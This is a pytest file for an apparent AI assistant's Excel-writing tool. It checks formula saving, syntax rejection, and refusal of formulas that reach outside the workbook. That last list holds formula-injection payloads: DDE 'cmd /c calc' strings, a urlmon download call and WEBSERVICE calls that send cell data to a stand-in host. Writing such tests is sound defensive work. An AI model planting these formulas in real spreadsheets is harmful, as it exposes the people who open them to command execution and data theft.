"""Formulas calculate in their workbook, and never reach outside of it."""

from __future__ import annotations

from collections.abc import Callable
from pathlib import Path

import pytest

openpyxl = pytest.importorskip("openpyxl")


def _write(call: Callable[..., str], file: Path, formula: object) -> str:
    cell = {"formula": formula}
    sheets = [
        {"name": "Costs 2026", "rows": [["Item", "Cost"], ["Rent", 1200], ["Total", cell]]},
        {"name": "Q1", "rows": [["Cost"], [5]]},
    ]
    return call("write_excel_workbook", path=str(file), sheets=sheets)


@pytest.mark.parametrize(
    ("given", "saved"),
    [
        ("=SUM(B2:B2)", "=SUM(B2:B2)"),
        ("SUM(B2:B2)", "=SUM(B2:B2)"),
        ("=sum($B$2:b2)", "=SUM($B$2:b2)"),
        ("=B2*1.19-5%", "=B2*1.19-5%"),
        ("=-(B2+1)^2", "=-(B2+1)^2"),
        ('=IF(B2>1,"a;b|[c]",TRUE)', '=IF(B2>1,"a;b|[c]",TRUE)'),
        ("='costs 2026'!B2+Q1!A2", "='Costs 2026'!B2+'Q1'!A2"),
        ("=SUM(B:B,2:2)", "=SUM(B:B,2:2)"),
        ('=VLOOKUP("Rent",A2:B2,2,FALSE)', '=VLOOKUP("Rent",A2:B2,2,FALSE)'),
        ("=TODAY()-1", "=TODAY()-1"),
        ("=SUM({1,2;3,4})", "=SUM({1,2;3,4})"),
        ("=ROUND(B2,)", "=ROUND(B2,)"),
        ("=IFS(B2>1,1)", "=_xlfn.IFS(B2>1,1)"),
        ("=_xlfn.XLOOKUP(1,A:A,B:B)", "=_xlfn.XLOOKUP(1,A:A,B:B)"),
        ('=HYPERLINK("#\'Q1\'!A1","First quarter")', '=HYPERLINK("#\'Q1\'!A1","First quarter")'),
    ],
)
def test_a_formula_is_saved_as_excel_stores_it(
    call: Callable[..., str], tmp_path: Path, given: str, saved: str
) -> None:
    file = tmp_path / "a.xlsx"

    answer = _write(call, file, given)

    cell = openpyxl.load_workbook(file)["Costs 2026"]["B3"]
    assert (cell.value, cell.data_type) == (saved, "f")
    assert "1 formula" in answer


def test_the_answer_says_that_hachi_can_not_see_the_result(
    call: Callable[..., str], tmp_path: Path
) -> None:
    file = tmp_path / "a.xlsx"

    answer = _write(call, file, "=SUM(B2:B2)")

    assert "calculates the formulas when it opens the file" in answer
    assert "Total\t\n" in call("read_file", path=str(file)) + "\n"


@pytest.mark.parametrize(
    "formula",
    [
        '=WEBSERVICE("https://a.example/?q="&B2)',
        '=webservice("https://a.example")',
        '=_xlfn.WEBSERVICE("https://a.example")',
        '=SUM(1,WEBSERVICE("https://a.example"))',
        '=HYPERLINK("https://a.example","Click")',
        "=HYPERLINK(A2)",
        '=HYPERLINK("#"&A2)',
        '=HYPERLINK("#[Book2.xlsx]Sheet1!A1")',
        '=HYPERLINK("#file:///etc/hosts")',
        '=IMAGE("https://a.example/a.png")',
        '=RTD("a.b",,"c")',
        '=DDE("soffice","a","b")',
        '=IMPORTXML("https://a.example","//a")',
        '=CUBEVALUE("Sales",A2)',
        "=INDIRECT(A2)",
        '=CALL("urlmon","URLDownloadToFileA","JJCCJJ",0,"https://a.example")',
        '=COPILOT("Sum up",A1:B2)',
        "=cmd|'/c calc'!A0",
        "=MSEXCEL|'\\..\\..\\cmd.exe /c calc'!''",
        "=[Book2.xlsx]Sheet1!A1",
        "='C:\\plans\\[Book2.xlsx]Sheet1'!A1",
        "='https://a.example/[Book2.xlsx]Sheet1'!A1",
        "=SUM([1]Sheet1!A1:A5)",
    ],
)
def test_a_formula_that_reaches_outside_is_refused_with_the_reason(
    call: Callable[..., str], tmp_path: Path, formula: str
) -> None:
    file = tmp_path / "a.xlsx"

    answer = _write(call, file, formula)

    assert answer.startswith("Error: Sheet 'Costs 2026', row 3, column 2")
    assert "outside the workbook" in answer
    assert not file.exists()


@pytest.mark.parametrize(
    ("formula", "problem"),
    [
        ("", "empty"),
        ("=", "empty"),
        ("=SUM(B2:B2", "bracket"),
        ("=SUM(B2:B2))", "can't read"),
        ("=)", "can't read"),
        ('="a', "can't read"),
        ("=SUM(B2;B3)", "commas"),
        ("=B2+", "nothing after"),
        ("=B2 B3", "nothing between"),
        ("=SUM (B2)", "SUM"),
        ("=*B2", "nothing before"),
        ("=SUMME(B2:B3)", "SUMME"),
        ("=MYMACRO(B2)", "MYMACRO"),
        ("=SUM(Budget)", "Budget"),
        ("='Costs 2027'!B2", "Costs 2027"),
        ("=Prices[Net]", "Prices[Net]"),
        ("=1_000*2", "1_000"),
        ("=inf", "inf"),
        ("=B2&\x07", "U+0007"),
        (f'="{"x" * 256}"', "255"),
        (f"=1{'+1' * 4_096}", "8,192"),
        (5, "row 3, column 2"),
        ({"formula": "=1"}, "row 3, column 2"),
    ],
    ids=str,
)
def test_a_formula_that_excel_could_not_open_is_refused(
    call: Callable[..., str], tmp_path: Path, formula: object, problem: str
) -> None:
    """Excel calls the whole workbook damaged if one formula has a mistake."""
    file = tmp_path / "a.xlsx"

    answer = _write(call, file, formula)

    assert answer.startswith("Error")
    assert problem in answer
    assert not file.exists()
